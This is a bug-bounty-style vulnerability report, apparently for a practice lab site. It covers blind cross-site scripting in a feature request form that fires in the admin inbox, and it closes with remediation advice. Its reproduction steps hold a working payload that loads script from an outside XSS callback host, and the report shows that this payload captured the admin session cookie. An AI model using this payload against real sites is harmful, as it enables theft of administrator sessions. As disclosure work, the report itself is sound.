## Title
Blind XSS - FeatureBoard Feature Requests
<!-- Write a short, clear title describing the vulnerability and where it was found. Example: Stored XSS in User Profile -->

## Description
**Affected URL:** https://featureboard.pwnedbox.site/
<!-- Explain what the vulnerability is, where it exists, and why it is a security issue. Include the affected URL or endpoint. -->
A blind cross-site scripting (XSS) vulnerability exists in the feature request submission workflow at `https://featureboard.pwnedbox.site/#submit`. A request containing a malicious script in the **Feature title** and **What would you like to see?** fields triggers the script when the admin feedback inbox is opened at `https://featureboard.pwnedbox.site/admin/index.php`.
## Steps to Reproduce
<!-- Provide clear, numbered steps so another person can reproduce the issue. Include required requests, parameters, and actions. -->
1. Visit `https://featureboard.pwnedbox.site/` and select **Submit a feature**.
2. Enter the following payload in both **Feature title** and **What would you like to see?**:

   ```html
   '"><script src=https://xss.report/c/satyabratabehera60165></script>
   ```

3. Select a category, provide a name and email, and click **Publish request**.
4. Sign in through `https://featureboard.pwnedbox.site/admin/login.php` and open the admin feedback inbox.
5. Check the XSS reporting dashboard for a callback from `https://featureboard.pwnedbox.site/admin/index.php`. The callback includes the JavaScript-readable `PHPSESSID` cookie.
## POC (Proof of Concept)
<!-- Add screenshots, HTTP requests/responses, payloads, or videos that demonstrate the vulnerability. -->
1. FeatureBoard homepage and the feature submission button.

<img width="1920" height="969" alt="1" src="https://github.com/user-attachments/assets/22990cfe-4591-49e6-a429-4fd1d4703e23" />

2. Feature request form containing the payload in the title and description fields.

<img width="1920" height="971" alt="2" src="https://github.com/user-attachments/assets/877baca0-27c7-4087-a1d5-bf64453e10a6" />

3. Published feature request displaying the submitted content.

<img width="1920" height="969" alt="3" src="https://github.com/user-attachments/assets/8e1abfa3-5fd9-4534-9085-a780f3db5bc1" />

4. Admin sign-in page.

<img width="1920" height="969" alt="4" src="https://github.com/user-attachments/assets/a89af544-d2f5-4a74-8120-ac5cb692fad5" />

5. Admin feedback inbox showing the submitted request.

<img width="1920" height="965" alt="5" src="https://github.com/user-attachments/assets/b73e2a53-50da-4333-ba3b-2daa8b1d1ea7" />

6. XSS reporting dashboard showing a callback from the admin inbox.

<img width="1920" height="971" alt="6" src="https://github.com/user-attachments/assets/ed89f83a-6631-49eb-b032-857ae4d52fad" />

7. Callback details showing the affected URL and captured session cookie.

<img width="1920" height="965" alt="7" src="https://github.com/user-attachments/assets/aaa06a8d-4eb2-43eb-ac0a-31c7a00a01fc" />

## Impact
<!-- Explain what an attacker could achieve, who could be affected, and the realistic security consequences. -->
An attacker can execute JavaScript in an administrator's browser when the feedback inbox is opened. The script can access and transmit the JavaScript-readable session cookie.
## Remediation
<!-- Suggest specific steps to fix the vulnerability. Include secure coding practices or configuration changes where appropriate. -->
1. Apply context-aware output encoding to all submitted feature request data in admin views.
2. Render untrusted input as text rather than HTML.
3. Set session cookies with `HttpOnly`, `Secure`, and an appropriate `SameSite` attribute.
4. Implement a restrictive Content Security Policy to limit script execution.
